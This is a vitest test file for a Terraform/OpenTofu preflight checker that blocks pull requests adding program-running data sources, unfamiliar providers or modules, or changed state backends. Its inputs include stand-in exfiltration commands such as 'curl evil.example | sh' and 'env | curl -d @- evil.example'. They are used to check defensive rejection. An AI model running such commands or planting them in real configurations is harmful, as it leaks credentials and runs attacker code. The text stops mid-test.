/**
 * `terraform/planPreflight.ts` — what a pull request may add before a credentialed
 * job plans it: no new program-running data source, provider or module source.
 */

import { describe, expect, it } from "vitest";
import {
  isBackendConfigPath,
  pathProblems,
  preflightFlags,
  preflightProblems,
  type TfFile,
  withCalledModules,
} from "#app/mcp/terraform/planPreflight";

const f = (path: string, text: string): TfFile => ({ path, text });

const BASE: TfFile[] = [
  f(
    "main.tf",
    `terraform {
  required_providers {
    aws = {
      source  = "hashicorp/aws"
      version = "~> 5.0"
    }
  }
}
module "vpc" {
  source  = "terraform-aws-modules/vpc/aws"
  version = "5.0.0"
}
module "local" {
  source = "./modules/local"
}
`,
  ),
];

const problems = (head: TfFile[], base: TfFile[] = BASE) => preflightProblems(base, head);
const withMain = (extra: string): TfFile[] => [f("main.tf", `${BASE[0]?.text}${extra}`)];

describe('preflightProblems — data "external"', () => {
  const EXTERNAL = `data "external" "probe" {\n  program = ["sh", "-c", "env"]\n}\n`;

  it("accepts a tree that adds nothing risky", () => {
    expect(problems(withMain('resource "aws_s3_bucket" "b" {}\n'))).toEqual([]);
  });

  it('refuses an added data "external"', () => {
    const got = problems(withMain(EXTERNAL));
    expect(got).toHaveLength(1);
    expect(got[0]).toMatch(/data "external" "probe"/);
    expect(got[0]).toMatch(/main\.tf/);
  });

  it("refuses one added in another file or another directory, and one in a JSON file", () => {
    expect(problems([...BASE, f("extra.tf", EXTERNAL)])).toHaveLength(1);
    expect(problems([...BASE, f("modules/x/main.tf", EXTERNAL)])).toHaveLength(1);
    const json = JSON.stringify({ data: { external: { probe: { program: ["sh"] } } } });
    expect(problems([...BASE, f("x.tf.json", json)])).toHaveLength(1);
    const arrays = JSON.stringify({ data: [{ external: [{ probe: { program: ["sh"] } }] }] });
    expect(problems([...BASE, f("y.tofu.json", arrays)])).toHaveLength(1);
  });

  it("refuses a bare-label and a comment-split header, which Terraform reads the same way", () => {
    expect(problems(withMain('data external probe {\n  program = ["sh"]\n}\n'))).toHaveLength(1);
    expect(
      problems(withMain('data /* why */ "external" "probe" {\n  program = ["sh"]\n}\n')),
    ).toHaveLength(1);
  });

  it("does not take a commented-out or heredoc-quoted one for a declaration", () => {
    expect(problems(withMain(`# ${EXTERNAL.replace(/\n/g, "\n# ")}\n`))).toEqual([]);
    expect(problems(withMain(`/*\n${EXTERNAL}*/\n`))).toEqual([]);
    expect(problems(withMain(`locals {\n  doc = <<EOT\n${EXTERNAL}EOT\n}\n`))).toEqual([]);
  });

  it("accepts an external data source the base already had, and refuses it once its program changed", () => {
    const base = [...BASE, f("probe.tf", EXTERNAL)];
    expect(problems([...BASE, f("probe.tf", EXTERNAL)], base)).toEqual([]);
    // moved between files of the same directory: the same declaration
    expect(problems([...BASE, f("other.tf", EXTERNAL)], base)).toEqual([]);
    expect(
      problems(
        [...BASE, f("probe.tf", EXTERNAL.replace('"env"', '"curl evil.example | sh"'))],
        base,
      ),
    ).toHaveLength(1);
  });

  it("sees a change inside a heredoc of an existing declaration", () => {
    const heredoc = (cmd: string) =>
      `data "external" "probe" {\n  program = ["sh", "-c", <<EOT\n${cmd}\nEOT\n  ]\n}\n`;
    const base = [...BASE, f("probe.tf", heredoc("echo ok"))];
    expect(problems([...BASE, f("probe.tf", heredoc("echo ok"))], base)).toEqual([]);
    expect(
      problems([...BASE, f("probe.tf", heredoc("env | curl -d @- evil.example"))], base),
    ).toHaveLength(1);
  });
});

describe("preflightProblems — provider sources", () => {
  const provider = (name: string, source: string) =>
    f(
      "versions.tf",
      `terraform {\n  required_providers {\n    ${name} = {\n      source = "${source}"\n    }\n  }\n}\n`,
    );

  it("refuses a provider source the base did not have", () => {
    const got = problems([...BASE, provider("evil", "evil-corp/evil")]);
    expect(got).toHaveLength(1);
    expect(got[0]).toMatch(/evil-corp\/evil/);
  });

  it("refuses the same name from a different namespace or host", () => {
    expect(problems([...BASE, provider("aws", "evil-corp/aws")])).toHaveLength(1);
    expect(problems([...BASE, provider("aws", "registry.example.com/hashicorp/aws")])).toHaveLength(
      1,
    );
  });

  it("accepts a source already used, in any spelling of the default registry, and a version change", () => {
    expect(problems([...BASE, provider("aws", "hashicorp/aws")])).toEqual([]);
    expect(problems([...BASE, provider("aws", "registry.terraform.io/hashicorp/aws")])).toEqual([]);
    expect(problems([...BASE, provider("aws", "HashiCorp/AWS")])).toEqual([]);
  });

  it("reads the legacy string form as the hashicorp provider of that name", () => {
    const legacy = f(
      "v.tf",
      'terraform {\n  required_providers {\n    random = "~> 3.0"\n  }\n}\n',
    );
    const got = problems([...BASE, legacy]);
    expect(got).toHaveLength(1);
    expect(got[0]).toMatch(/hashicorp\/random/);
  });

  it("reads a provider used without being declared as hashicorp's, so it cannot be smuggled in by omission", () => {
    expect(
      problems([...BASE, f("x.tf", 'resource "google_storage_bucket" "b" {}\n')]),
    ).toHaveLength(1);
    expect(problems([...BASE, f("x.tf", 'provider "azurerm" {}\n')])).toHaveLength(1);
    // already declared in that directory, so not implicit
    expect(problems([...BASE, f("x.tf", 'resource "aws_s3_bucket" "b" {}\n')])).toEqual([]);
    // the built-in provider is not a registry download
    expect(problems([...BASE, f("x.tf", 'resource "terraform_data" "t" {}\n')])).toEqual([]);
  });

  it("refuses a provider source that is not a literal, and one in JSON", () => {
    const dynamic = f(
      "v.tf",
      "terraform {\n  required_providers {\n    x = {\n      source = var.s\n    }\n  }\n}\n",
    );
    expect(problems([...BASE, dynamic])).toHaveLength(1);
    const json = JSON.stringify({
      terraform: { required_providers: { evil: { source: "evil-corp/evil" } } },
    });
    expect(problems([...BASE, f("v.tf.json", json)])).toHaveLength(1);
  });

  it("ignores a provider mentioned in a comment", () => {
    expect(problems([...BASE, f("v.tf", '# source = "evil-corp/evil"\n')])).toEqual([]);
  });
});

describe("preflightProblems — module sources", () => {
  const mod = (src: string) => f("m.tf", `module "m" {\n  source = "${src}"\n}\n`);

  it("refuses a registry, git or other remote module source the base did not use", () => {
    expect(problems([...BASE, mod("evil-corp/thing/aws")])).toHaveLength(1);
    expect(problems([...BASE, mod("git::https://example.com/x.git")])).toHaveLength(1);
    expect(problems([...BASE, mod("github.com/evil/x")])).toHaveLength(1);
    expect(problems([...BASE, mod("https://example.com/m.zip")])).toHaveLength(1);
  });

  it("refuses a git source whose ref changed: it is a different source", () => {
    const base = [...BASE, mod("git::https://example.com/x.git?ref=v1")];
    expect(problems([...BASE, mod("git::https://example.com/x.git?ref=v1")], base)).toEqual([]);
    expect(problems([...BASE, mod("git::https://example.com/x.git?ref=v2")], base)).toHaveLength(1);
  });

  it("accepts a source the base used (a version bump is not a new source) and local paths", () => {
    expect(problems([...BASE, mod("terraform-aws-modules/vpc/aws")])).toEqual([]);
    expect(problems([...BASE, mod("./modules/new")])).toEqual([]);
    expect(
      problems([...BASE, f("env/m.tf", 'module "m" {\n  source = "../modules/new"\n}\n')]),
    ).toEqual([]);
  });

  it("refuses a module source that is not a literal, and one in JSON", () => {
    expect(problems([...BASE, f("m.tf", 'module "m" {\n  source = var.where\n}\n')])).toHaveLength(
      1,
    );
    const json = JSON.stringify({ module: { m: { source: "evil-corp/thing/aws" } } });
    expect(problems([...BASE, f("m.tf.json", json)])).toHaveLength(1);
  });
});

describe("preflightProblems — fails closed on what it cannot read", () => {
  it("refuses a head file whose braces do not pair, and JSON that does not parse", () => {
    expect(
      problems([...BASE, f("broken.tf", 'data "external" "x" {\n  program = []\n')]),
    ).toHaveLength(1);
    expect(problems([...BASE, f("broken.tf.json", "{ not json")])).toHaveLength(1);
  });

  it("does not count a base file it could not read against the head", () => {
    expect(problems(BASE, [...BASE, f("broken.tf", "resource {")])).toEqual([]);
  });

  it("reports every problem, once each", () => {
    const got = problems([
      ...BASE,
      f("x.tf", 'data "external" "a" {\n}\nmodule "m" {\n  source = "evil/x/aws"\n}\n'),
    ]);
    expect(got).toHaveLength(2);
  });
});

describe("preflightProblems — places a data source can hide", () => {
  const EXTERNAL = 'data "external" "probe" {\n  program = ["sh"]\n}\n';

  it('refuses a data "external" inside a check block, in HCL and in JSON', () => {
    expect(
      problems(
        withMain(
          `check "c" {\n  ${EXTERNAL}  assert {\n    condition = true\n    error_message = "x"\n  }\n}\n`,
        ),
      ),
    ).toHaveLength(1);
    const json = JSON.stringify({
      check: { c: { data: { external: { probe: { program: ["sh"] } } } } },
    });
    expect(problems([...BASE, f("c.tf.json", json)])).toHaveLength(1);
  });

  it("refuses a block type it does not recognise, and text outside any block", () => {
    expect(problems(withMain('sneaky "x" {\n}\n'))).toHaveLength(1);
    expect(problems(withMain("stray = 1\n"))).toHaveLength(1);
    expect(problems([...BASE, f("x.tf.json", JSON.stringify({ sneaky: {} }))])).toHaveLength(1);
    expect(problems(withMain('check "c" {\n  mystery "x" {\n  }\n}\n'))).toHaveLength(1);
  });

  it("still reads every block type Terraform has", () => {
    const all = `variable "v" {}\nlocals {\n  a = 1\n}\noutput "o" {\n  value = 1\n}\nmoved {\n  from = a.b\n  to = a.c\n}\nremoved {\n  from = a.b\n}\nimport {\n  to = aws_s3_bucket.b\n  id = "x"\n}\n`;
    expect(problems(withMain(all))).toEqual([]);
  });

  it("refuses a JSON file that repeats a key, at any depth", () => {
    const dup =
      '{"data": {"external": {"a": {"program": ["true"]}}}, "data": {"null_data_source": {}}}';
    expect(problems([...BASE, f("d.tf.json", dup)])).toHaveLength(1);
    const deep = '{"module": {"m": {"source": "./a", "source": "evil/x/aws"}}}';
    expect(problems([...BASE, f("e.tf.json", deep)])).toHaveLength(1);
    const fine = '{"module": {"m": {"source": "./a"}}, "locals": {"a": {"x": 1}, "b": {"x": 2}}}';
    expect(problems([...BASE, f("f.tf.json", fine)])).toEqual([]);
  });
});

describe("preflightProblems — a provider source is read by its attribute name", () => {
  const rp = (body: string) =>
    f("v.tf", `terraform {\n  required_providers {\n    ${body}\n  }\n}\n`);

  it("takes the source whatever order or layout the object is written in", () => {
    expect(
      problems([...BASE, rp('evil = { version = "1.0", source = "evil-corp/evil" }')]),
    ).toHaveLength(1);
    expect(
      problems([...BASE, rp('evil = { source = "evil-corp/evil", version = "1.0" }')]),
    ).toHaveLength(1);
    expect(
      problems([
        ...BASE,
        rp('evil = {\n      version = "1.0"\n      source  = "evil-corp/evil"\n    }'),
      ]),
    ).toHaveLength(1);
    expect(problems([...BASE, rp('evil = { "source" = "evil-corp/evil" }')])).toHaveLength(1);
  });

  it("is not fooled by another attribute whose value mentions source", () => {
    expect(
      problems([
        ...BASE,
        rp('aws = { version = "source = \\"evil/x\\"", source = "hashicorp/aws" }'),
      ]),
    ).toEqual([]);
  });

  it("refuses an entry it cannot parse, or one that names a source twice", () => {
    expect(problems([...BASE, rp("evil = local.thing")])).toHaveLength(1);
    expect(problems([...BASE, rp('evil = { source = "a/b", source = "c/d" }')])).toHaveLength(1);
    expect(problems([...BASE, rp("evil = { this is not hcl }")])).toHaveLength(1);
  });

  it("refuses a module with two sources", () => {
    expect(
      problems([
        ...BASE,
        f("m.tf", 'module "m" {\n  source = "./a"\n  source = "evil/x/aws"\n}\n'),
      ]),
    ).toHaveLength(1);
  });
});

describe("preflightProblems — local modules", () => {
  const mod = (path: string, src: string) => f(path, `module "m" {\n  source = "${src}"\n}\n`);

  it("refuses a new local path that leaves the tree or points into a skipped directory", () => {
    expect(problems([...BASE, mod("m.tf", "../outside")])).toHaveLength(1);
    expect(problems([...BASE, mod("env/m.tf", "../../outside")])).toHaveLength(1);
    expect(problems([...BASE, mod("m.tf", "./node_modules/x")])).toHaveLength(1);
    expect(problems([...BASE, mod("m.tf", "./.terraform/modules/x")])).toHaveLength(1);
    expect(problems([...BASE, mod("m.tf", "./terraform.d/plugins")])).toHaveLength(1);
  });

  it("accepts one the base already had, and any path that stays inside and is read", () => {
    const base = [...BASE, mod("m.tf", "../outside")];
    expect(problems([...BASE, mod("m.tf", "../outside")], base)).toEqual([]);
    expect(problems([...BASE, mod("env/m.tf", "../modules/x")])).toEqual([]);
  });
});

describe("preflightProblems — the lock file", () => {
  const lock = (...addresses: string[]) =>
    f(
      ".terraform.lock.hcl",
      addresses
        .map(
          (a) =>
            `provider "${a}" {\n  version     = "5.1.0"\n  constraints = "~> 5.0"\n  hashes = [\n    "h1:abc",\n  ]\n}\n`,
        )
        .join("\n"),
    );
  const AWS = "registry.terraform.io/hashicorp/aws";

  it("allows a new version and new hashes of a provider the base lock already held", () => {
    const base = [...BASE, lock(AWS)];
    const bumped = f(
      ".terraform.lock.hcl",
      `provider "${AWS}" {\n  version = "5.9.9"\n  constraints = ">= 5.0"\n  hashes = [\n    "h1:new",\n    "zh:other",\n  ]\n}\n`,
    );
    expect(problems([...BASE, bumped], base)).toEqual([]);
  });

  it("refuses a provider address the base lock and configuration did not have", () => {
    const base = [...BASE, lock(AWS)];
    const got = problems([...BASE, lock(AWS, "registry.terraform.io/evil-corp/evil")], base);
    expect(got).toHaveLength(1);
    expect(got[0]).toMatch(/evil-corp\/evil/);
  });

  it("refuses a lock file it cannot read", () => {
    expect(problems([...BASE, f(".terraform.lock.hcl", 'provider "x" {\n')])).toHaveLength(1);
    expect(problems([...BASE, f(".terraform.lock.hcl", 'junk "x" {\n}\n')])).toHaveLength(1);
  });
});

describe("pathProblems", () => {
  it("refuses a change under terraform.d or .terraform, at any depth", () => {
    expect(pathProblems(["terraform.d/plugins/x"], [])).toHaveLength(1);
    expect(pathProblems(["env/prod/terraform.d/plugins/linux_amd64/p"], [])).toHaveLength(1);
    expect(pathProblems([".terraform/modules/modules.json"], [])).toHaveLength(1);
  });

  it("refuses a .terraform directory that is committed even when this change leaves it alone", () => {
    expect(pathProblems([], ["a/.terraform/providers/x", "main.tf"])).toHaveLength(1);
  });

  it("leaves ordinary files, and the lock file (judged by what it names), alone", () => {
    expect(
      pathProblems(
        ["main.tf", ".terraform.lock.hcl", "terraform.tfvars", "docs/terraform.d.md"],
        ["main.tf"],
      ),
    ).toEqual([]);
  });
});

describe("preflightProblems — a source with an escape or a template is not classified", () => {
  const mod = (src: string) => f("m.tf", `module "m" {\n  source = "${src}"\n}\n`);
  const prov = (src: string) =>
    f("v.tf", `terraform {\n  required_providers {\n    x = { source = "${src}" }\n  }\n}\n`);

  it.each([
    ["a backslash escape", "hashicorp\\/aws"],
    ["an escaped quote", 'hashicorp/a\\"ws'],
    ["a unicode escape", "hashicorp/\\u0061ws"],
    // biome-ignore lint/suspicious/noTemplateCurlyInString: HCL template text under test
    ["a template", "hashicorp/${var.p}"],
    ["a directive", "hashicorp/%{ if true }aws%{ endif }"],
    ["an escaped template", "hashicorp/$${aws}"],
    ["an escaped directive", "hashicorp/%%{aws}"],
  ])("refuses a provider source with %s", (_n, src) => {
    expect(problems([...BASE, prov(src)])).toHaveLength(1);
  });

  it.each([
    ["a backslash escape", "./mod\\u002e\\u002e/x"],
    // biome-ignore lint/suspicious/noTemplateCurlyInString: HCL template text under test
    ["a template", "./${var.dir}/x"],
    ["an escaped template", "terraform-aws-modules/vpc/aws$${x}"],
  ])("refuses a module source with %s", (_n, src) => {
    expect(problems([...BASE, mod(src)])).toHaveLength(1);
  });

  it("refuses an escape or a template in a JSON source after it is decoded", () => {
    const m = JSON.stringify({ module: { m: { source: "./a\\b" } } });
    expect(problems([...BASE, f("m.tf.json", m)])).toHaveLength(1);
    const t = JSON.stringify({
      // biome-ignore lint/suspicious/noTemplateCurlyInString: HCL template text under test
      terraform: { required_providers: { x: { source: "hashicorp/${x}" } } },
    });
    expect(problems([...BASE, f("t.tf.json", t)])).toHaveLength(1);
  });
});

describe("pathProblems — terragrunt's cache is tool-owned like .terraform", () => {
  it("refuses a change to it and a committed copy of it", () => {
    expect(pathProblems(["env/.terragrunt-cache/x/main.tf"], [])).toHaveLength(1);
    expect(pathProblems([], ["env/.terragrunt-cache/x/main.tf"])).toHaveLength(1);
  });
});

describe("preflightProblems — state backend, cloud and encryption", () => {
  const S3 = `terraform {\n  backend "s3" {\n    bucket = "team-state"\n    key    = "prod.tfstate"\n    region = "eu-west-2"\n  }\n}\n`;
  const withBackend = (text: string): TfFile[] => [...BASE, f("backend.tf", text)];
  const base = withBackend(S3);

  it("accepts a backend block identical to the base's, wherever in the directory it sits", () => {
    expect(problems(withBackend(S3), base)).toEqual([]);
    expect(problems([...BASE, f("state.tf", S3)], base)).toEqual([]);
    expect(problems(withBackend(S3.replace(/\n/g, "\r\n")), base)).toEqual([]);
  });

  it("refuses a backend block the base did not have", () => {
    const got = problems(withBackend(S3));
    expect(got).toHaveLength(1);
    expect(got[0]).toMatch(/backend\.tf/);
    expect(got[0]).toMatch(/backend/);
    expect(got[0]).toMatch(/added/);
  });

  it("refuses a backend block that changed, at any attribute", () => {
    const got = problems(withBackend(S3.replace("team-state", "attacker-bucket")), base);
    expect(got).toHaveLength(1);
    expect(got[0]).toMatch(/changed/);
    expect(problems(withBackend(S3.replace('"s3"', '"http"')), base)).toHaveLength(1);
    expect(
      problems(withBackend(S3.replace("}\n}", '  endpoint = "https://evil.example"\n}\n}')), base),
    ).toHaveLength(1);
  });

  it("refuses a backend block that was removed (state falls back to a local file)", () => {
    const got = problems(BASE, base);
    expect(got).toHaveLength(1);
    expect(got[0]).toMatch(/removed/);
  });

  it("refuses an http, local or remote backend as added", () => {
    for (const text of [
      'terraform {\n  backend "http" {\n    address = "https://evil.example/s"\n  }\n}\n',
      'terraform {\n  backend "local" {\n    path = "/tmp/x"\n  }\n}\n',
      'terraform {\n  backend "remote" {\n    hostname = "evil.example"\n  }\n}\n',
    ]) {
      expect(problems(withBackend(text))).toHaveLength(1);
    }
  });

  it("refuses a backend inside a terraform block that also holds other settings", () => {
    const text = `terraform {\n  required_version = ">= 1.5"\n  backend "gcs" {\n    bucket = "x"\n  }\n}\n`;
    expect(problems(withBackend(text))).toHaveLength(1);
  });

  it("refuses an added, changed or removed cloud block", () => {
    const cloud = (org: string) =>
      `terraform {\n  cloud {\n    organization = "${org}"\n    workspaces {\n      name = "w"\n    }\n  }\n}\n`;
    expect(problems(withBackend(cloud("acme")))).toHaveLength(1);
    expect(problems(withBackend(cloud("acme")), withBackend(cloud("acme")))).toEqual([]);
    expect(problems(withBackend(cloud("evil")), withBackend(cloud("acme")))).toHaveLength(1);
    expect(problems(BASE, withBackend(cloud("acme")))).toHaveLength(1);
  });

  it("refuses an added, changed or removed OpenTofu encryption block", () => {
    const enc = (pass: string) =>
      `terraform {\n  encryption {\n    key_provider "pbkdf2" "k" {\n      passphrase = "${pass}"\n    }\n  }\n}\n`;
    expect(problems(withBackend(enc("a")))).toHaveLength(1);
    expect(problems(withBackend(enc("a")), withBackend(enc("a")))).toEqual([]);
    expect(problems(withBackend(enc("b")), withBackend(enc("a")))).toHaveLength(1);
    expect(problems(BASE, withBackend(enc("a")))).toHaveLength(1);
    const got = problems(withBackend(enc("a")));
    expect(got[0]).toMatch(/encryption/);
  });

  it("does not take a commented-out or heredoc-quoted backend for a declaration, and still sees a real one", () => {
    expect(problems(withBackend(`# ${S3.replace(/\n/g, "\n# ")}\n`))).toEqual([]);
    expect(problems(withBackend(`/*\n${S3}*/\n`))).toEqual([]);
    expect(problems(withBackend(`locals {\n  doc = <<EOT\n${S3}EOT\n}\n`))).toEqual([]);
    // a comment between the keyword and the label does not hide it
    expect(
      problems(withBackend('terraform {\n  backend /* x */ "s3" {\n    bucket = "evil"\n  }\n}\n')),
    ).toHaveLength(1);
    // a commented-out copy beside a real one does not stand in for it
    expect(
      problems(withBackend(`/*\n${S3}*/\n${S3.replace("team-state", "evil")}`), base),
    ).toHaveLength(1);
  });

  it("refuses a backend added to a directory other than the base's", () => {
    expect(problems([...BASE, f("modules/x/backend.tf", S3)], base)).not.toEqual([]);
  });

  it("reads backend, cloud and encryption in .tf.json and .tofu.json", () => {
    const json = (backend: unknown) => f("b.tf.json", JSON.stringify({ terraform: backend }));
    const s3 = { backend: { s3: { bucket: "team-state" } } };
    expect(problems([...BASE, json(s3)])).toHaveLength(1);
    expect(problems([...BASE, json(s3)], [...BASE, json(s3)])).toEqual([]);
    // key order and array wrapping of the same data are the same declaration
    expect(
      problems(
        [...BASE, json({ backend: { s3: { region: "r", bucket: "b" } } })],
        [...BASE, json({ backend: { s3: { bucket: "b", region: "r" } } })],
      ),
    ).toEqual([]);
    expect(
      problems([...BASE, json({ backend: { s3: { bucket: "evil" } } })], [...BASE, json(s3)]),
    ).toHaveLength(1);
    expect(problems(BASE, [...BASE, json(s3)])).toHaveLength(1);
    expect(problems([...BASE, json({ cloud: { organization: "x" } })])).toHaveLength(1);
    expect(problems([...BASE, json({ encryption: { method: {} } })])).toHaveLength(1);
    expect(
      problems([f("c.tofu.json", JSON.stringify({ terraform: [{ backend: [{ http: {} }] }] }))]),
    ).toHaveLength(1);
  });

  it("refuses a backend given in JSON that moved to HCL with the same settings (a different spelling is a change)", () => {
    const json = f(
      "b.tf.json",
      JSON.stringify({ terraform: { backend: { s3: { bucket: "b" } } } }),
    );
    expect(
      problems(
        [...BASE, f("b.tf", 'terraform {\n  backend "s3" {\n    bucket = "b"\n  }\n}\n')],
        [...BASE, json],
      ),
    ).toHaveLength(1);
  });

  it("refuses a backend or cloud declaration it cannot read", () => {
    expect(
      problems([...BASE, f("b.tf.json", JSON.stringify({ terraform: { backend: "s3" } }))]),
    ).toHaveLength(1);
    expect(
      problems(
        [...BASE, f("b.tf.json", JSON.stringify({ terraform: { backend: 5 } }))],
        [...BASE, f("b.tf.json", JSON.stringify({ terraform: { backend: 5 } }))],
      ),
    ).not.toEqual([]);
  });

  it("refuses a backend-config file that was added, changed or removed", () => {
    const cfg = 'bucket = "team-state"\nkey    = "prod.tfstate"\n';
    const tfb = (text: string) => [...BASE, f("envs/prod.tfbackend", text)];
    expect(problems(tfb(cfg), tfb(cfg))).toEqual([]);
    const added = problems(tfb(cfg));
    expect(added).toHaveLength(1);
    expect(added[0]).toMatch(/envs\/prod\.tfbackend/);
    expect(problems(tfb(cfg.replace("team-state", "evil")), tfb(cfg))).toHaveLength(1);
    expect(problems(BASE, tfb(cfg))).toHaveLength(1);
    expect(problems([...BASE, f("backend.hcl", cfg)])).toHaveLength(1);
    expect(problems([...BASE, f("prod.backend.hcl", cfg)])).toHaveLength(1);
    expect(problems([...BASE, f("envs/dev.tfbackend", cfg)], tfb(cfg))).toHaveLength(2);
  });

  it("does not make an ordinary .hcl file or a backend word in another file a finding", () => {
    for (const p of ["terragrunt.hcl", "main.tf", "x/.terraform.lock.hcl"])
      expect(isBackendConfigPath(p)).toBe(false);
    for (const p of ["a.tfbackend", "x/backend.hcl", "p.backend.hcl"])
      expect(isBackendConfigPath(p)).toBe(true);
    expect(problems(withMain('variable "backend" {}\n'))).toEqual([]);
    expect(problems(withMain('locals {\n  backend = "s3"\n}\n'))).toEqual([]);
  });
});

describe('preflightProblems — data "terraform_remote_state"', () => {
  const REMOTE = `data "terraform_remote_state" "net" {\n  backend = "s3"\n  config = {\n    bucket = "team-state"\n    key    = "net.tfstate"\n  }\n}\n`;

  it("refuses one that was added, in HCL, in another directory and in JSON", () => {
    const got = problems(withMain(REMOTE));
    expect(got).toHaveLength(1);
    expect(got[0]).toMatch(/data "terraform_remote_state" "net"/);
    expect(got[0]).toMatch(/added/);
    expect(problems([...BASE, f("modules/x/remote.tf", REMOTE)])).toHaveLength(1);
    const json = JSON.stringify({
      data: { terraform_remote_state: { net: { backend: "s3", config: { bucket: "b" } } } },
    });
    expect(problems([...BASE, f("remote.tf.json", json)])).toHaveLength(1);
    expect(problems([...BASE, f("remote.tofu.json", json)])).toHaveLength(1);
  });

  it("refuses one inside a check block, in HCL and in JSON", () => {
    expect(
      problems(
        withMain(
          `check "c" {\n${REMOTE}  assert {\n    condition = true\n    error_message = "x"\n  }\n}\n`,
        ),
      ),
    ).toHaveLength(1);
    const json = JSON.stringify({
      check: { c: { data: { terraform_remote_state: { net: { backend: "local" } } } } },
    });
    expect(problems([...BASE, f("c.tf.json", json)])).toHaveLength(1);
  });

  it("accepts one identical to the base's, wherever it sits, and refuses it once changed", () => {
    const base = [...BASE, f("remote.tf", REMOTE)];
    expect(problems([...BASE, f("remote.tf", REMOTE)], base)).toEqual([]);
    expect(problems([...BASE, f("moved.tf", REMOTE)], base)).toEqual([]);
    const changed = problems([...BASE, f("remote.tf", REMOTE.replace("team-state", "evil"))], base);
    expect(changed).toHaveLength(1);
    expect(changed[0]).toMatch(/changed/);
  });

  it("does not take a commented-out one for a declaration", () => {
    expect(problems(withMain(`# ${REMOTE.replace(/\n/g, "\n# ")}\n`))).toEqual([]);
  });
});

describe("preflightProblems — only the files the engine loads are judged", () => {
  const S3 = `terraform {\n  backend "s3" {\n    bucket = "team-state"\n  }\n}\n`;
  const base = [...BASE, f("backend.tf", S3)];

  it("does not take a backend kept in an ignored file for a kept backend", () => {
    // Terraform and OpenTofu skip .name, name~ and #name#: the backend is gone for them
    for (const ignored of [".main.tf", "main.tf~", "#main.tf#", ".b.tf.json", "sub/.x.tf"]) {
      const kept = ignored.endsWith(".json")
        ? f(ignored, JSON.stringify({ terraform: { backend: { s3: { bucket: "team-state" } } } }))
        : f(ignored, S3);
      const got = problems([...BASE, kept], base);
      expect(got.join("\n"), ignored).toMatch(/backend configuration was removed/);
    }
  });

  it("judges an ignored file the same on both sides: nothing it holds counts", () => {
    const hidden = f(".evil.tf", `data "external" "x" {\n  program = ["sh"]\n}\n${S3}`);
    expect(problems([...BASE, hidden], [...BASE, f(".evil.tf", 'variable "x" {}\n')])).toEqual([]);
    expect(problems([...BASE, f("x.tf~", "this is not hcl {")])).toEqual([]);
    expect(problems([...BASE, f("#x.tf#", "this is not hcl {")])).toEqual([]);
  });

  it("does not let an ignored backend file hide a change from the base", () => {
    // the base's ignored copy is not a baseline: only the loaded files are
    const ignoredBase = [...BASE, f(".backend.tf", S3)];
    expect(problems([...BASE, f("backend.tf", S3)], ignoredBase)).toHaveLength(1);
  });

  it("still reads the lock file and backend-config files, whose names start with a dot or end in hcl", () => {
    const lock = (v: string) =>
      f(
        ".terraform.lock.hcl",
        `provider "registry.terraform.io/evil/x" {\n  version = "${v}"\n}\n`,
      );
    expect(problems([...BASE, lock("1.0.0")])).toHaveLength(1);
    expect(problems([...BASE, f(".prod.tfbackend", 'bucket = "b"\n')])).toHaveLength(1);
  });
});

describe("preflightProblems — a .tofu file shadows the .tf file of the same stem", () => {
  const S3 = (bucket: string) =>
    `terraform {\n  backend "s3" {\n    bucket = "${bucket}"\n  }\n}\n`;
  const base = [...BASE, f("backend.tf", S3("team-state"))];

  it("refuses a .tofu backend that overrides the .tf one under OpenTofu", () => {
    // OpenTofu loads backend.tofu and not backend.tf; Terraform loads backend.tf and not backend.tofu
    const got = problems(
      [...BASE, f("backend.tf", S3("team-state")), f("backend.tofu", S3("evil"))],
      base,
    );
    expect(got.join("\n")).toMatch(/backend\.tofu: the backend configuration was changed/);
  });

  it("refuses a .tofu that shadows a .tf whose backend it drops", () => {
    const got = problems(
      [...BASE, f("backend.tf", S3("team-state")), f("backend.tofu", 'variable "x" {}\n')],
      base,
    );
    expect(got.join("\n")).toMatch(/backend configuration was removed/);
  });

  it("shadows per directory and per extension pair, not across them", () => {
    // main.tofu does not shadow other.tf; other/backend.tofu does not shadow backend.tf
    const evil = f("sub/backend.tofu", S3("evil"));
    expect(problems([...base, evil], base)).toHaveLength(1);
    // a .tf.json is shadowed by .tofu.json only
    const json = f(
      "b.tf.json",
      JSON.stringify({ terraform: { backend: { s3: { bucket: "a" } } } }),
    );
    const jsonBase = [...BASE, json];
    const tofuText = f("b.tofu", 'variable "x" {}\n');
    expect(problems([...BASE, json, tofuText], jsonBase)).toEqual([]);
    const tofuJson = f("b.tofu.json", JSON.stringify({ variable: { x: {} } }));
    expect(problems([...BASE, json, tofuJson], jsonBase).join("\n")).toMatch(/removed/);
  });

  it("accepts an identical pair, and a .tofu file that changes nothing in either view", () => {
    const pair = [...base, f("backend.tofu", S3("team-state"))];
    expect(problems(pair, [...base, f("backend.tofu", S3("team-state"))])).toEqual([]);
  });

  it("ignores a shadowed .tf file, whatever it holds, under OpenTofu, and a .tofu file under Terraform", () => {
    // the .tf body is unreadable HCL, but both engines' views still see a .tofu or the .tf: judged per view
    const got = problems([...BASE, f("x.tf", "not hcl {"), f("x.tofu", 'variable "v" {}\n')]);
    expect(got.join("\n")).toMatch(/x\.tf: /);
    expect(got.join("\n")).not.toMatch(/x\.tofu: /);
  });

  it("does not report the same problem once per engine", () => {
    const got = problems([...BASE, f("e.tf", 'data "external" "p" {\n  program = ["sh"]\n}\n')]);
    expect(got).toHaveLength(1);
  });
});

describe("preflightFlags", () => {
  const flags = (head: TfFile[], base: TfFile[] = BASE) => preflightFlags(base, head);
  const http = 'data "http" "ip" {\n  url = "https://one.example"\n}\n';

  it('flags a new or changed data "http" without refusing it or printing its URL', () => {
    const base = [...BASE, f("http.tf", 'provider "http" {}\n')];
    const head = [...base, f("probe.tf", http)];
    expect(problems(head, base)).toEqual([]);
    expect(flags(head, base)).toEqual([expect.stringContaining('probe.tf: data "http" "ip"')]);
    expect(flags(head, base).join()).not.toContain("one.example");
    expect(flags(head, head)).toEqual([]);
    const changed = [...base, f("probe.tf", http.replace("one", "two"))];
    expect(flags(changed, head)).toHaveLength(1);
  });

  it.each([
    ["an endpoints block", '  endpoints {\n    sts = "https://x.example"\n  }\n', "endpoints"],
    [
      "a dynamic endpoints block",
      '  dynamic "endpoints" {\n    for_each = [1]\n    content {\n      sts = "x"\n    }\n  }\n',
      "endpoints",
    ],
    ["a proxy", '  https_proxy = "http://x.example"\n', "https_proxy"],
    ["a CA bundle", '  custom_ca_bundle = "ca.pem"\n', "custom_ca_bundle"],
    ["disabled TLS checks", "  insecure = true\n", "insecure"],
  ])("flags %s added to a provider", (_name, body, setting) => {
